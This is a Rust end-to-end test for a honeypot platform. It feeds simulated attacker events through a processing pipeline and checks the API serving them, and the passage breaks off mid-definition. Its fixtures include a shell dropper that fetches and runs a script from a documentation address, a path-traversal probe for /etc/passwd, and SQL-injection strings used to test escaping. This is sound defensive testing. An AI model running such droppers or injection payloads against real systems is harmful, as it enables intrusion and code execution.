//! The end-to-end proof: what a farm node publishes goes through the workers pipeline into the
//! stores, and the API's HTTP surface serves it back, consistently.
//!
//! * `farm_to_api_on_the_doubles`: the in-process bus and `rsh-store`'s in-memory doubles,
//!   shared by the workers and the API. Always runs.
//! * `farm_to_api_on_real_backends` (in `store::docker`'s style): NATS JetStream, ClickHouse,
//!   PostgreSQL and RustFS from the dev stack's pinned images, only when every image is present
//!   locally (never pulled).
//!
//! The dependency goes one way: `rsh-api` dev-depends on `rsh-workers` (and `rsh-bus`) for
//! this test; `rsh-workers` knows nothing of the API.
//!
//! The stream (documentation addresses only): a brute force with seven passwords and a
//! honeytoken presented as one of them; a second source reusing one of those passwords; an
//! exploit request answered by a replica, then a dropped shell script whose bytes sit in the
//! object store; a known request then a novel probe answered by a twin; a session on an
//! internal decoy. Between two phases an analyst acknowledges an alert through the API, and
//! the pipeline then updates the same alert.
//!
//! The events carry fixed dates, and nothing here depends on the day the tests run: the
//! in-process bus and the store doubles run on [`ScenarioClock`], and where a real server
//! stamps the machine's time (JetStream, ClickHouse) the bounds that compare it with the
//! events' dates are widened.

use crate::common::{self, Harness, relaxed};
use crate::store::docker as dk;

#[path = "../../../rsh-core/tests/common/mod.rs"]
#[allow(clippy::duplicate_mod)]
mod core_common;

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::net::IpAddr;
use std::sync::Arc;
use std::time::{Duration, Instant};

use bytes::Bytes;
use http::{Method, StatusCode};
use rsh_api::backend::live::{LiveTail, TailLimits};
use rsh_api::backend::objects::{Bucket, Buckets};
use rsh_api::backend::{BackendLimits, StoreBackend};
use rsh_api::modules::honeytokens::model::{
    MintError, MintRequest, Minted, TokenClass, TokenDescriptor, TokenMinter,
};
use rsh_api::modules::live::LiveHub;
use rsh_api::modules::live::pins::{MemoryPinNotifier, PinNotifier};
use rsh_api::modules::sessions::model::SessionStore;
use rsh_base::{CapturedCredential, CapturedSecret, Env, SystemEnv, TestEnv};
use rsh_bus::jetstream::{JetStreamBus, NatsAuth, NatsConfig, Secret as BusSecret};
use rsh_bus::memory::MemoryBus;
use rsh_bus::traits::Provisioner;
use rsh_bus::{ConsumerSpec, OutboundMessage, StorageKind, StreamSpec, Telemetry, Topology};
use rsh_core::event::HoneytokenKind;
use rsh_core::event::{ArtifactOrigin, CredentialAttempt, SessionBlock};
use rsh_core::ids::{DecoyId, Id, SessionId};
use rsh_core::{Dataset, Event, ExposureClass, Fidelity, ResponseSource, Timestamp};
use rsh_honeytoken::{
    Case, Discriminator, KeyEntry, KeyId, Keyring, KindClass, KindSpec, Minter, MinterConfig,
    NamedAlphabet, PlacementId,
};
use rsh_store::config::QueryLimits;
use rsh_store::events::{EventStore, Filter, Order, SearchQuery, TimeRange};
use rsh_store::objects::{MemoryObjects, ObjectKind, S3ObjectStore};
use rsh_store::state::model::{Honeytoken, ObjectRecord, TokenState};
use rsh_store::state::{
    MemoryStateStore, RowQuery, SessionRow, StateStore, StateStoreExt, model as state_model,
};
use rsh_workers::app::{self, BusHandles, StoreHandles};
use rsh_workers::config::{StoreKind, WorkersConfig};
use rsh_workers::harness::{ScenarioClock, TEST_START_UNIX_SECS};
use rsh_workers::records::PlacementInfo;
use rsh_workers::sinks::store::{DocKind, StoreBackends, StoreSinks};
use rsh_workers::source::BusSource;
use rsh_workers::stage::Services;
use rsh_workers::stages::credentials::CredentialSources;
use rsh_workers::stages::enrich::{MemoryPlacements, PlacementDirectory};
use rsh_workers::{Pipeline, Registry};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

// ---------------------------------------------------------------------------------------------
// The stream
// ---------------------------------------------------------------------------------------------

const FARM: &str = "farm-1";
/// Passwords of the brute force (never to be seen in clear anywhere downstream).
const PASSWORDS: [&str; 6] = [
    "Winter2026!api-a",
    "Winter2026!api-b",
    "Summer2026#api-c",
    "Autumn2026$api-d",
    "Spring2026%api-e",
    "Monsoon2026^api-f",
];
/// The password of the attempt published after the analyst's acknowledgement.
const LATE_PASSWORD: &str = "Equinox2026&api-g";
const SRC_BRUTE: &str = "203.0.113.31";
const SRC_REUSE: &str = "203.0.113.32";
const SRC_FILE: &str = "192.0.2.41";
const SRC_WEB: &str = "198.51.100.77";
const SRC_INTERNAL: &str = "192.0.2.99";
const SAMPLE_HOST: &str = "203.0.113.66";
const UA: &str = "python-requests/2.31.0";
const PROBE: &str = "/remote/hostcheck_validate?file=../../../../../../etc/passwd%00";
/// A user name chosen to break a naive query builder: quotes, a statement terminator, both
/// SQL comment sequences, a backslash, dollar quoting, the `LIKE` wildcards `%` and `_`
/// (`adm_in` would match `adm'in` if `_` were a wildcard), and a non-ASCII letter.
const HOSTILE_USER: &str = "adm'in\"); DROP TABLE events; -- /* x */ \\ $$ %_ caf\u{e9}";
const HOSTILE_PASSWORD: &str = "Quartz-hostile-2026#v";

fn workers_fixture(stage: &str, name: &str) -> String {
    format!(
        "{}/../rsh-workers/tests/fixtures/stage-{stage}/{name}",
        env!("CARGO_MANIFEST_DIR")
    )
}

/// rsh-core's sample of `ds` (the farm's own event shapes), without the farm-side verdicts
/// the pipeline computes (attribution, actor, novelty) unless the caller keeps them.
fn sample(ds: Dataset) -> Event {
    let mut ev = core_common::sample_events()
        .into_iter()
        .find(|e| e.dataset() == ds)
        .expect("a sample per dataset");
    ev.rshoney.attribution = None;
    ev.rshoney.actor = None;
    ev.rshoney.novelty = None;
    ev
}

fn at(secs: i64) -> Timestamp {
    Timestamp::from_unix_seconds(i64::try_from(TEST_START_UNIX_SECS).unwrap() + secs).unwrap()
}

/// `ev` re-addressed: session, source, decoy, time and a unique event id.
fn readdress(mut ev: Event, sid: &str, ip: &str, decoy: &str, secs: i64, n: u64) -> Event {
    ev.rshoney.session = Some(SessionBlock {
        id: Some(sid.to_owned()),
        ..Default::default()
    });
    let src = ev.source.get_or_insert_with(Default::default);
    src.ip = Some(ip.parse::<IpAddr>().unwrap());
    ev.decoy_mut().id = Some(decoy.to_owned());
    ev.timestamp = at(secs);
    ev.event.id = Some(format!("{n:032x}"));
    ev
}

#[allow(clippy::too_many_arguments)]
fn credential(
    user: &str,
    password: &str,
    sid: &str,
    ip: &str,
    decoy: &str,
    secs: i64,
    n: u64,
) -> Event {
    let mut ev = sample(Dataset::Credential);
    let cap = CapturedCredential {
        mechanism: "password".into(),
        username: Some(user.into()),
        domain: None,
        workstation: None,
        secret: CapturedSecret::Plaintext {
            password: password.into(),
        },
    };
    let a = CredentialAttempt::from_captured("ssh", &cap, None);
    ev.user = a.user;
    ev.rshoney.credential = Some(a.credential);
    readdress(ev, sid, ip, decoy, secs, n)
}

/// An HTTP request for `target`, answered by `source`.
fn http(
    target: &str,
    source: ResponseSource,
    sid: &str,
    ip: &str,
    decoy: &str,
    secs: i64,
    n: u64,
) -> Event {
    let mut ev = sample(Dataset::Http);
    let url = ev.url.get_or_insert_with(Default::default);
    url.original = Some(target.to_owned());
    url.path = Some(target.split('?').next().unwrap_or_default().to_owned());
    url.query = target.split_once('?').map(|(_, q)| q.to_owned());
    ev.user_agent.get_or_insert_with(Default::default).original = Some(UA.to_owned());
    let r = ev.response_mut();
    r.source = Some(source);
    match source {
        ResponseSource::Replica => {
            r.fidelity = Some(Fidelity::Exact);
            r.route = Some("GET /remote/login".into());
        }
        _ => {
            r.fidelity = Some(Fidelity::Real);
            r.route = None;
        }
    }
    readdress(ev, sid, ip, decoy, secs, n)
}

/// A short shell text that fetches and runs a next stage (assembled from fragments: no
/// ready-made dropper line in the repository).
fn dropper_text(host: &str) -> Vec<u8> {
    let fetch = ["wg", "et"].concat();
    let perm = ["chm", "od"].concat();
    format!(
        "#!/bin/sh\ncd /tmp; {fetch} http://{host}/b.sh -O /tmp/.b; {perm} +x /tmp/.b; /tmp/.b\n"
    )
    .into_bytes()
}

fn file_event(sid: &str, decoy: &str, secs: i64, n: u64, sha256: &str, size: u64) -> Event {
    let mut ev = readdress(sample(Dataset::File), sid, SRC_FILE, decoy, secs, n);
    let f = ev.file.get_or_insert_with(Default::default);
    f.name = Some("b.sh".to_owned());
    f.size = Some(size);
    f.hash.get_or_insert_with(Default::default).sha256 = Some(sha256.to_owned());
    let a = ev.rshoney.artifact.get_or_insert_with(Default::default);
    a.origin = Some(ArtifactOrigin::Upload);
    a.names = Some(vec!["b.sh".to_owned()]);
    let o = a.object.get_or_insert_with(Default::default);
    o.sha256 = Some(sha256.to_owned());
    o.size = Some(size);
    ev
}

/// One bus message, as a farm node publishes it.
#[derive(Clone)]
struct Msg {
    subject: String,
    payload: Vec<u8>,
    bus_id: String,
}

fn msg(ev: &Event) -> Msg {
    Msg {
        subject: format!(
            "rsh.farm.{}",
            ev.dataset().as_str().trim_start_matches("rshoney.")
        ),
        payload: serde_json::to_vec(ev).unwrap(),
        bus_id: format!("api-e2e-{}", ev.event.id.clone().unwrap_or_default()),
    }
}

/// A constructed session and what the API must say about it.
#[derive(Debug, Clone)]
struct Expect {
    source: &'static str,
    decoy: String,
    events: u64,
    credentials: u64,
    first: Timestamp,
    last: Timestamp,
}

struct Scenario {
    env: Arc<TestEnv>,
    first: Vec<Msg>,
    second: Vec<Msg>,
    ids_first: BTreeSet<String>,
    ids_all: BTreeSet<String>,
    sessions: BTreeMap<String, Expect>,
    brute: String,
    reuse: String,
    file_session: String,
    novel: String,
    internal: String,
    d_ssh: String,
    d_web: String,
    d_int: String,
    sample: Vec<u8>,
    sample_sha: String,
    token_id: Id<rsh_core::ids::kind::Honeytoken>,
    /// Values that must appear nowhere downstream.
    secrets: Vec<String>,
    services: Services,
}

/// The farm's honeytoken keyring and a minter over it.
fn test_minter(env: &TestEnv) -> Arc<Minter> {
    let spec = KindSpec::single(
        "test-api-key",
        KindClass::ApiKey,
        rsh_honeytoken::FormatSpec::charset("rshk_", NamedAlphabet::Base62, 30, Case::Sensitive),
    );
    let ring = Keyring::new(vec![KeyEntry::generate(KeyId(1), env)]).unwrap();
    Arc::new(Minter::from_specs(ring, &[spec], MinterConfig::default()).unwrap())
}

/// The API's minter port over `rsh-honeytoken`'s minter: what the integration wires in
/// production (the API itself ships a development minter only).
struct KeyringMinter {
    minter: Arc<Minter>,
    env: Arc<dyn Env>,
    next: std::sync::atomic::AtomicU32,
}

impl TokenMinter for KeyringMinter {
    fn descriptors(&self) -> Vec<TokenDescriptor> {
        vec![TokenDescriptor {
            id: "test-api-key".into(),
            kind: HoneytokenKind::ApiKey,
            class: TokenClass::ApiKey,
            default: true,
        }]
    }

    fn mint<'a>(
        &'a self,
        request: &'a MintRequest,
    ) -> rsh_base::BoxFuture<'a, Result<Minted, MintError>> {
        Box::pin(async move {
            if request.kind != HoneytokenKind::ApiKey {
                return Err(MintError::WrongKind);
            }
            let n = self.next.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            let placement = self
                .minter
                .new_placement(PlacementId(n), self.env.as_ref())
                .map_err(|e| MintError::Unavailable(e.to_string()))?;
            let t = self
                .minter
                .mint(
                    "test-api-key",
                    &placement,
                    &Discriminator::None,
                    self.env.as_ref(),
                )
                .map_err(|e| MintError::Unavailable(e.to_string()))?;
            Ok(Minted {
                descriptor: "test-api-key".into(),
                class: TokenClass::ApiKey,
                value: t.value.clone(),
                username: None,
                registry_id: format!("test-{n}"),
                minter_placement: n,
                key_id: 1,
            })
        })
    }
}

/// A honeytoken created through the API.
struct ApiToken {
    minter: Arc<Minter>,
    id: Id<rsh_core::ids::kind::Honeytoken>,
    value: String,
    placement: u32,
}

fn scenario(seed: u64, token: &ApiToken) -> Scenario {
    let env = Arc::new(TestEnv::new(TEST_START_UNIX_SECS, seed));
    let d_ssh = DecoyId::generate(env.as_ref()).to_string();
    let d_web = DecoyId::generate(env.as_ref()).to_string();
    let d_int = DecoyId::generate(env.as_ref()).to_string();
    let sid = || SessionId::generate(env.as_ref()).to_string();
    let (brute, reuse, file_session, novel, internal) = (sid(), sid(), sid(), sid(), sid());

    // The honeytoken the API minted, planted on the SSH decoy (per the placement directory).
    let minter = token.minter.clone();
    let token_id = token.id;
    let mut placements = HashMap::new();
    placements.insert(
        token.placement,
        PlacementInfo {
            honeytoken_id: Some(token_id.to_string()),
            decoy_id: Some(d_ssh.clone()),
            planted_in: Some("/srv/app/.env".into()),
            ..PlacementInfo::default()
        },
    );
    let keys = rsh_credintel::InMemoryKeyProvider::new();
    keys.add_encryption_key(rsh_credintel::KeyId::new("enc-api"), [7u8; 32], true);
    keys.add_pepper(rsh_credintel::KeyId::new("pep-api"), [9u8; 32], true);
    let services = Services::new()
        .with(Arc::new(minter.scanner(env.clone() as Arc<dyn Env>)))
        .with(Arc::new(MemoryPlacements(placements)) as Arc<dyn PlacementDirectory>)
        .with(CredentialSources {
            keys: Some(Arc::new(keys)),
            ..CredentialSources::default()
        });

    let sample_bytes = dropper_text(SAMPLE_HOST);
    let sample_sha = hex::encode(Sha256::digest(&sample_bytes));

    let mut n = 0xa91e_0000u64;
    let mut next = || {
        n += 1;
        n
    };
    let mut first = Vec::new();
    // The brute force: five attempts, the honeytoken, all within a minute.
    for (i, pw) in PASSWORDS.iter().take(5).enumerate() {
        first.push(credential(
            "admin",
            pw,
            &brute,
            SRC_BRUTE,
            &d_ssh,
            100 + i as i64,
            next(),
        ));
    }
    first.push(credential(
        "svc-backup",
        &token.value,
        &brute,
        SRC_BRUTE,
        &d_ssh,
        106,
        next(),
    ));
    // The same tool trying a hostile user name.
    first.push(credential(
        HOSTILE_USER,
        HOSTILE_PASSWORD,
        &brute,
        SRC_BRUTE,
        &d_ssh,
        107,
        next(),
    ));
    // Another source reusing two of the brute force's passwords.
    first.push(credential(
        "admin",
        PASSWORDS[0],
        &reuse,
        SRC_REUSE,
        &d_ssh,
        150,
        next(),
    ));
    first.push(credential(
        "root",
        PASSWORDS[5],
        &reuse,
        SRC_REUSE,
        &d_ssh,
        151,
        next(),
    ));
    // An exploit request (rsh-core's sample: a known vulnerability, answered by a replica),
    // then a dropped file.
    let mut exploit = readdress(
        sample(Dataset::Http),
        &file_session,
        SRC_FILE,
        &d_web,
        200,
        next(),
    );
    exploit.rshoney.attribution = core_common::sample_events()
        .into_iter()
        .find(|e| e.dataset() == Dataset::Http)
        .and_then(|e| e.rshoney.attribution);
    first.push(exploit);
    first.push(file_event(
        &file_session,
        &d_web,
        210,
        next(),
        &sample_sha,
        sample_bytes.len() as u64,
    ));
    // A known request, then a novel probe answered by a twin.
    first.push(http(
        "/remote/login",
        ResponseSource::Replica,
        &novel,
        SRC_WEB,
        &d_web,
        300,
        next(),
    ));
    first.push(http(
        PROBE,
        ResponseSource::Twin,
        &novel,
        SRC_WEB,
        &d_web,
        301,
        next(),
    ));
    // An internal decoy touched.
    let mut ssh = readdress(
        sample(Dataset::Ssh),
        &internal,
        SRC_INTERNAL,
        &d_int,
        400,
        next(),
    );
    ssh.decoy_mut().exposure = Some(ExposureClass::Internal);
    first.push(ssh);
    // After the analyst's acknowledgement: one more attempt in the brute-force session.
    let second = [credential(
        "admin",
        LATE_PASSWORD,
        &brute,
        SRC_BRUTE,
        &d_ssh,
        120,
        next(),
    )];

    let mut sessions: BTreeMap<String, Expect> = BTreeMap::new();
    let mut ids_first = BTreeSet::new();
    let mut ids_all = BTreeSet::new();
    for (phase, ev) in first
        .iter()
        .map(|e| (1, e))
        .chain(second.iter().map(|e| (2, e)))
    {
        let id = ev.event.id.clone().unwrap();
        if phase == 1 {
            ids_first.insert(id.clone());
        }
        assert!(ids_all.insert(id), "unique input ids");
        let sid = ev
            .rshoney
            .session
            .as_ref()
            .and_then(|s| s.id.clone())
            .unwrap();
        let ip = ev.source.as_ref().and_then(|s| s.ip).unwrap().to_string();
        let source = [SRC_BRUTE, SRC_REUSE, SRC_FILE, SRC_WEB, SRC_INTERNAL]
            .into_iter()
            .find(|s| *s == ip)
            .unwrap();
        let e = sessions.entry(sid).or_insert(Expect {
            source,
            decoy: ev
                .rshoney
                .decoy
                .as_ref()
                .and_then(|d| d.id.clone())
                .unwrap_or_default(),
            events: 0,
            credentials: 0,
            first: ev.timestamp,
            last: ev.timestamp,
        });
        e.events += 1;
        e.credentials += u64::from(ev.dataset() == Dataset::Credential);
        e.first = e.first.min(ev.timestamp);
        e.last = e.last.max(ev.timestamp);
    }
    let mut secrets: Vec<String> = PASSWORDS.iter().map(|s| (*s).to_owned()).collect();
    secrets.push(LATE_PASSWORD.to_owned());
    secrets.push(HOSTILE_PASSWORD.to_owned());
    secrets.push(token.value.clone());
    Scenario {
        env,
        first: first.iter().map(msg).collect(),
        second: second.iter().map(msg).collect(),
        ids_first,
        ids_all,
        sessions,
        brute,
        reuse,
        file_session,
        novel,
        internal,
        d_ssh,
        d_web,
        d_int,
        sample: sample_bytes,
        sample_sha,
        token_id,
        secrets,
        services,
    }
}

// ---------------------------------------------------------------------------------------------
// Bus, workers, stores
// ---------------------------------------------------------------------------------------------

fn topology() -> Topology {
    let stream = |name: &str, subjects: &[&str]| StreamSpec {
        name: name.into(),
        subjects: subjects.iter().map(|s| (*s).to_owned()).collect(),
        max_age_secs: 0,
        max_bytes: 0,
        max_messages: 0,
        max_message_bytes: 0,
        replicas: 1,
        duplicate_window_secs: 120,
        storage: StorageKind::Memory,
    };
    Topology {
        streams: vec![
            stream("EVENTS", &["rsh.farm.>"]),
            stream("QUARANTINE", &["rsh.dlq.>"]),
        ],
        consumers: vec![ConsumerSpec {
            stream: "EVENTS".into(),
            name: "ingest".into(),
            filter_subjects: vec![],
            ack_wait_ms: 30_000,
            max_deliveries: 20,
            dead_letter_subject: Some("rsh.dlq.ingest".into()),
            max_ack_pending: 1000,
        }],
        kv_buckets: vec![],
    }
}

/// The scenario's events lie within its first minutes; the bus and the store doubles run an
/// hour after its start.
fn scenario_clock() -> Arc<dyn Env> {
    Arc::new(ScenarioClock::new(TEST_START_UNIX_SECS + 3600))
}

/// Longer than any time this test will run after the scenario's dates.
const CENTURY_SECS: u64 = 100 * 365 * 86_400;

/// The in-process bus and the clock it stamps with.
fn memory_bus() -> (BusHandles, Arc<dyn Env>) {
    let telemetry = Telemetry::default();
    let env = scenario_clock();
    let bus = Arc::new(MemoryBus::new(env.clone(), telemetry.clone()));
    (BusHandles::memory(bus, telemetry), env)
}

async fn publish(bus: &BusHandles, msgs: &[Msg]) {
    for m in msgs {
        bus.publisher
            .publish(
                OutboundMessage::new(m.subject.clone(), m.payload.clone())
                    .producer_id(FARM)
                    .schema_version("1")
                    .idempotency_key(m.bus_id.clone()),
            )
            .await
            .unwrap();
    }
}

/// The workers' configuration: every stage this stream exercises, the store sinks.
fn workers_config(kind: StoreKind) -> WorkersConfig {
    let yaml = format!(
        "sinks: {{ events: {{ kind: store }}, derived: {{ kind: store }} }}\n\
         state: {{ kind: store, name: api-e2e }}\n\
         stages:\n  alert: {{ rules_file: \"{}\", engine_file: \"{}\", emit: {{ updated: true }} }}\n  malware: {{}}\n  \
         cluster: {{ descriptor_file: \"{}\" }}\n",
        workers_fixture("alert", "illustrative-rules.yaml"),
        workers_fixture("alert", "illustrative-engine.yaml"),
        workers_fixture("cluster", "illustrative-descriptor.yaml"),
    );
    let mut cfg = WorkersConfig::parse(&yaml).unwrap();
    cfg.store.kind = kind;
    cfg.pipeline.lanes = 2;
    cfg.pipeline.tick_interval_ms = 0;
    cfg.pipeline.checkpoint_interval_ms = 3_600_000;
    cfg.pipeline.heartbeat_ms = 1_000;
    cfg.pipeline.fetch_wait_ms = 100;
    let s = &mut cfg.store.sinks;
    s.ingest.linger_ms = 20;
    s.ingest.retry_base_ms = 20;
    s.ingest.retry_max_ms = 200;
    s.events_policy.max_delay_ms = 50;
    s.derived_policy.max_delay_ms = 50;
    cfg.ops.disabled = true;
    cfg
}

async fn start_workers(
    cfg: &WorkersConfig,
    bus: &BusHandles,
    store: &StoreHandles,
    sc: &Scenario,
) -> Pipeline {
    let services = app::store_services(sc.services.clone(), cfg, store);
    let state = app::build_state(&cfg.state, Some(bus), Some(&store.backends))
        .await
        .unwrap();
    let sinks = app::build_sinks(&cfg.sinks, Some(bus), Some(&store.sinks)).unwrap();
    let consumer = bus
        .consumers
        .bind_consumer("EVENTS", "ingest")
        .await
        .unwrap();
    app::pipeline_builder(cfg, sc.env.clone(), Registry::builtin(), services)
        .state(state)
        .sinks(sinks)
        .start(Box::new(BusSource::new(vec![consumer])))
        .await
        .unwrap()
}

/// Every stored event in a month around the stream, through the events store's query API.
async fn stored(events: &dyn EventStore) -> Vec<Event> {
    let start = i64::try_from(TEST_START_UNIX_SECS).unwrap();
    let mut q = SearchQuery {
        range: TimeRange::new(
            Timestamp::from_unix_seconds(start - 30 * 86_400).unwrap(),
            Timestamp::from_unix_seconds(start + 30 * 86_400).unwrap(),
        ),
        filter: Filter::All,
        columns: None,
        order: Order::OldestFirst,
        limit: 1_000,
        after: None,
    };
    let mut out = Vec::new();
    loop {
        let page = events.search(&q).await.unwrap();
        for r in &page.rows {
            out.push(r.event().unwrap());
        }
        match page.next {
            Some(c) => q.after = Some(c),
            None => return out,
        }
    }
}

async fn wait_stored(events: &dyn EventStore, ids: &BTreeSet<String>, what: &str) {
    let deadline = Instant::now() + Duration::from_secs(90);
    loop {
        let have: BTreeSet<String> = stored(events)
            .await
            .into_iter()
            .filter_map(|e| e.event.id)
            .collect();
        let missing = ids.difference(&have).count();
        if missing == 0 {
            return;
        }
        assert!(
            Instant::now() < deadline,
            "{what}: {missing} event(s) never stored"
        );
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

/// Waits until the pipeline holds nothing.
async fn wait_idle(p: &Pipeline) {
    let deadline = Instant::now() + Duration::from_secs(90);
    while p.status().in_flight > 0 || p.status().received == 0 {
        assert!(Instant::now() < deadline, "stalled: {:?}", p.status());
        p.checkpoint().await.unwrap();
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    p.checkpoint().await.unwrap();
}

/// Every row of every table (deleted ones included), paged at the store, as text.
/// Also returns the number of rows per non-empty table.
async fn every_row(state: &dyn StateStore) -> (String, BTreeMap<&'static str, usize>) {
    let mut out = Vec::new();
    let mut counts = BTreeMap::new();
    for t in state_model::all_tables() {
        let mut q = RowQuery::new(500);
        q.include_deleted = true;
        loop {
            let page = state.query_rows(t, &q).await.unwrap();
            for r in &page.rows {
                out.push(format!("{}: {:?}", t.name, r));
                *counts.entry(t.name).or_default() += 1;
            }
            match page.next {
                Some(c) => q.after = Some(c),
                None => break,
            }
        }
    }
    (out.join("\n"), counts)
}

/// Where both sides read and write.
struct Shared {
    /// The workers' view.
    workers: StoreBackends,
    /// The API's view of the same stores.
    api: Arc<StoreBackend>,
}

/// The doubles, shared: one state store, one events store, one artifacts bucket.
fn shared_doubles(store_env: Arc<dyn Env>, api_env: Arc<dyn Env>) -> Shared {
    let query_limits = QueryLimits::default();
    let state: Arc<MemoryStateStore> = Arc::new(MemoryStateStore::new(store_env.clone()));
    let events = Arc::new(rsh_store::events::MemoryEventStore::new(
        store_env.clone(),
        query_limits,
        1_000_000,
    ));
    let artifacts = Arc::new(MemoryObjects::new(store_env.clone()));
    let bucket = || -> Arc<dyn Bucket> { Arc::new(MemoryObjects::new(store_env.clone())) };
    let mut workers = StoreBackends::memory(store_env.clone());
    workers.state = state.clone();
    workers.events = events.clone();
    workers.objects = artifacts.clone();
    let api = Arc::new(StoreBackend::new(
        state,
        events,
        query_limits,
        Buckets {
            captures: bucket(),
            artifacts,
            samples: bucket(),
            profiles: bucket(),
        },
        api_env,
        BackendLimits::default(),
    ));
    Shared { workers, api }
}

// ---------------------------------------------------------------------------------------------
// Reading through the API
// ---------------------------------------------------------------------------------------------

/// Every response body the test read (scanned for secrets at the end).
#[derive(Default)]
struct Seen(parking_lot::Mutex<Vec<String>>);

impl Seen {
    fn keep(&self, r: &common::Resp) {
        self.0.lock().push(r.text());
    }
    fn all(&self) -> String {
        self.0.lock().join("\n")
    }
}

async fn get_ok(h: &Harness, seen: &Seen, path: &str, token: &str) -> Value {
    let r = h.get(path, token).await;
    seen.keep(&r);
    assert_eq!(r.status, StatusCode::OK, "{path}: {}", r.text());
    r.json
}

/// Every item of a list, following cursors with pages of `page` items.
async fn all_items(h: &Harness, seen: &Seen, path: &str, token: &str, page: usize) -> Vec<Value> {
    let sep = if path.contains('?') { '&' } else { '?' };
    let mut url = format!("{path}{sep}limit={page}");
    let mut out = Vec::new();
    for _ in 0..1_000 {
        let body = get_ok(h, seen, &url, token).await;
        let items = body["items"].as_array().cloned().unwrap_or_default();
        assert!(items.len() <= page, "{url}: page larger than its limit");
        out.extend(items);
        match body["next_cursor"].as_str().or(body["next"].as_str()) {
            Some(c) if !c.is_empty() => {
                url = format!("{path}{sep}limit={page}&cursor={}", enc(c));
            }
            _ => return out,
        }
    }
    panic!("{path}: more than a thousand pages");
}

/// `s` as a quoted value of the filter language.
fn quoted(s: &str) -> String {
    format!("\"{}\"", s.replace('\\', "\\\\").replace('"', "\\\""))
}

fn enc(q: &str) -> String {
    let mut out = String::new();
    for b in q.bytes() {
        if b.is_ascii_alphanumeric() || b"-_.~".contains(&b) {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

fn ids_of_key(items: &[Value], key: &str) -> Vec<String> {
    items
        .iter()
        .map(|v| v[key].as_str().unwrap_or_default().to_owned())
        .collect()
}

/// The honeytoken alert names the trip's session and source.
fn trip_alerts_agree(alerts: &[Value], session: &str, source: &str) -> bool {
    alerts.iter().any(|a| {
        a["rule"] == "high.honeytoken-trip"
            && a["source_ip"] == source
            && a["sessions"]
                .as_array()
                .is_some_and(|s| s.iter().any(|x| x == session))
    })
}

fn ids_of(items: &[Value]) -> Vec<String> {
    items
        .iter()
        .map(|v| v["id"].as_str().unwrap_or_default().to_owned())
        .collect()
}

/// The pipeline's alerts of `rule`, as the API lists them.
async fn alerts_of(h: &Harness, seen: &Seen, token: &str, rule: &str) -> Vec<Value> {
    all_items(
        h,
        seen,
        &format!("/api/v1/alerts?q={}", enc(&format!("rule:{rule}"))),
        token,
        50,
    )
    .await
}

async fn wait_alert(
    h: &Harness,
    seen: &Seen,
    token: &str,
    rule: &str,
    ok: impl Fn(&Value) -> bool,
) -> Value {
    let deadline = Instant::now() + Duration::from_secs(60);
    loop {
        if let Some(a) = alerts_of(h, seen, token, rule).await.into_iter().find(&ok) {
            return a;
        }
        assert!(Instant::now() < deadline, "no alert {rule} as expected");
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

/// Attacker-chosen strings through every list's filter, sort and cursor: matched as data or
/// refused as a client error, never a server error, never a match they should not have.
async fn hostile_reads(h: &Harness, seen: &Seen, token: &str, sc: &Scenario, attempts: usize) {
    let path = |list: &str, q: &str| format!("{list}?q={}", enc(q));
    // Exactly the hostile attempt, its name intact.
    let exact = all_items(
        h,
        seen,
        &path(
            "/api/v1/credentials/attempts",
            &format!("username:{}", quoted(HOSTILE_USER)),
        ),
        token,
        5,
    )
    .await;
    assert_eq!(exact.len(), 1, "{exact:#?}");
    assert_eq!(exact[0]["username"], HOSTILE_USER);
    assert_eq!(exact[0]["session_id"], sc.brute.as_str());
    // Wildcards of the store's query language are literal characters here.
    for q in [
        "username:adm_in*",
        "username:adm%",
        "username:\"%\"",
        "username:\"_\"",
        "username:\"adm'in\\\"); DROP TABLE events; --\"",
    ] {
        let none = all_items(h, seen, &path("/api/v1/credentials/attempts", q), token, 5).await;
        assert!(none.is_empty(), "{q}: {none:#?}");
    }
    // Sorted by the hostile column, two at a time: the cursors carry the string.
    let by_name = all_items(
        h,
        seen,
        "/api/v1/credentials/attempts?sort=username,-at",
        token,
        2,
    )
    .await;
    assert_eq!(by_name.len(), attempts);
    let unique: BTreeSet<String> = ids_of(&by_name).into_iter().collect();
    assert_eq!(unique.len(), attempts, "no attempt twice, none skipped");

    // Every list, on its stores: a quoted value, a comment, a statement, a bare phrase.
    let probes = [
        "' OR '1'='1",
        "x'); DROP TABLE alerts; --",
        "*/ OR 1=1 /*",
        "\\'; SELECT 1; --",
        "$$; DROP TABLE sessions; $$",
        HOSTILE_USER,
    ];
    let lists: [(&str, &[&str]); 6] = [
        ("/api/v1/sessions", &["decoy", "source.ip"]),
        ("/api/v1/alerts", &["title", "rule", "decoy"]),
        ("/api/v1/actors", &[]),
        ("/api/v1/credentials/attempts", &["username", "service"]),
        ("/api/v1/artifacts", &["sha256"]),
        ("/api/v1/honeytokens/trips", &["token"]),
    ];
    for (list, fields) in lists {
        for p in probes {
            let mut queries = vec![quoted(p)];
            queries.extend(fields.iter().map(|f| format!("{f}:{}", quoted(p))));
            for q in queries {
                let url = format!("{}&limit=50", path(list, &q));
                let r = h.get(&url, token).await;
                seen.keep(&r);
                assert!(
                    r.status == StatusCode::OK || r.status.is_client_error(),
                    "{url}: {} {}",
                    r.status,
                    r.text()
                );
                if r.status == StatusCode::OK {
                    // Only a genuine match: the hostile attempt by its user name, or the
                    // session that carried it.
                    for item in r.json["items"].as_array().into_iter().flatten() {
                        assert!(
                            p == HOSTILE_USER
                                && (item["username"] == HOSTILE_USER
                                    || item["id"] == sc.brute.as_str()),
                            "{url} matched {item}"
                        );
                    }
                }
            }
        }
        // A forged cursor and a hostile sort are client errors.
        for bad in [
            format!("{list}?cursor={}", enc("' OR 1=1 --")),
            format!(
                "{list}?cursor={}",
                enc("eyJrIjpbIicpOyBEUk9QIFRBQkxFIHg7IC0tIl19")
            ),
            format!("{list}?sort={}", enc("id;DROP TABLE x")),
            format!("{list}?sort={}", enc("-id/**/,id")),
        ] {
            let r = h.get(&bad, token).await;
            seen.keep(&r);
            assert!(
                r.status.is_client_error(),
                "{bad}: {} {}",
                r.status,
                r.text()
            );
        }
    }
}

// ---------------------------------------------------------------------------------------------
// The run
// ---------------------------------------------------------------------------------------------

struct Run<'a> {
    label: &'static str,
